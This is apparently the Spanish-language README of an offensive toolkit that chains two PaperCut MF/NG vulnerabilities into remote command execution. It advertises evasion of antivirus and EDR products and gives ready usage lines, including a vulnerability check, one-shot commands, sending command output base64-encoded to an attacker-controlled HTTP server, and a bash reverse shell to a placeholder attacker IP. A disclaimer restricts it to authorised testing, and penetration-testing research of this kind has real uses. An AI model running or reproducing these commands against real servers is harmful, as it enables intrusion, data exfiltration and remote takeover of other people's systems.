# PaperCut RCE Toolkit — CVE-2026-81578 / CVE-2026-82078

> ⚠️ **AVISO LEGAL — USO EXCLUSIVAMENTE EDUCATIVO Y EN ENTORNOS AUTORIZADOS**
>
> Esta herramienta se distribuye **únicamente con fines de investigación en seguridad, auditoría y pruebas de penetración**.
> El uso de esta herramienta contra sistemas sin **autorización explícita y por escrito** del propietario es **ilegal** en la mayoría de jurisdicciones y constituye un delito penal.
>
> El autor **no se hace responsable** del mal uso, daños directos o indirectos, ni de las consecuencias legales derivadas del uso indebido de este software.
> **Si no tienes permiso expreso para atacar el objetivo, NO uses esta herramienta.**

---

## 📖 Descripción

Implementación propia en **Python3** de las vulnerabilidades **CVE-2026-81578** y **CVE-2026-82078** en **PaperCut MF / NG**, encadenadas para lograr **Ejecución Remota de Comandos (RCE)** sobre el servidor objetivo.

El script está inspirado en el exploit clásico de `meterpreter`, pero resuelve dos problemas importantes que hacen inservible la versión original en un entorno real:

1. **Detección por antivirus / EDR.** Los payloads generados por `meterpreter` son ampliamente firmados y detectados por soluciones antimalware modernas (Defender, CrowdStrike, SentinelOne, etc.). Este proyecto **no utiliza binarios compilados** de meterpreter ni shellcode ofuscado reconocible.

2. **Ejecución de comandos aislados.** El exploit original de meterpreter **solo permite abrir una reverse shell**; si el objetivo tiene egress filtering, IDS/IPS o simplemente no hay conectividad saliente, el exploit se vuelve inútil. Este toolkit permite **enviar comandos puntuales de forma individual** (equivalente a un "one-shot command execution") sin necesidad de mantener una sesión interactiva ni un canal reverso persistente.

---

## 🎯 Vulnerabilidades

| CVE              | Componente               |
|------------------|--------------------------|
| CVE-2026-81578   | PaperCut MF / NG         |
| CVE-2026-82078   | PaperCut MF / NG         |

> 🔗 Referencias oficiales: *(añade aquí los links al advisory del vendor y a tu writeup)*

---

## ✨ Características

- ✅ Escrito **100% en Python 3** (sin dependencias binarias externas).
- ✅ **Bypass de AV/EDR** al no utilizar payloads de meterpreter compilados.
- ✅ **Ejecución de comandos aislados** (no requiere reverse shell ni canal persistente).
- ✅ Soporte para **múltiples modos de ejecución**:
  - Comando único ciego (`--cmd "whoami"`).
  - Permite recibir el output del comando a travez de http en un servidor remoto (`--exfil http://TU_IP:8000`), recibiras algo como (`"GET /cGFwZXJjdXQK HTTP/1.1" 404`).

---
## ⚙️ Modo de uso:
```bash
### Validar si la versión evaluada es vulnerable 
  python3 Papercut_rce.py --url https://TARGET:9191 --check

### Ejecutar comando aislado 
  python3 Papercut_rce.py --url https://TARGET:9191 --cmd "id"

### Ejecutar comando aislado en servidor Windows
  python3 Papercut_rce.py --url https://TARGET:9191 --windows --cmd "whoami"

#### Ejecutar comando y recibir output a través de HTTP en base64 en nuestro servidor
  python3 Papercut_rce.py --url https://TARGET:9191 --cmd "id" --exfil http://TU_IP:8000       

#### Ejemplo de reverse shell
  python3 Papercut_rce.py --url https://TARGET:9191 --cmd "bash -i >& /dev/tcp/TU_IP/4444 0>&1"

```
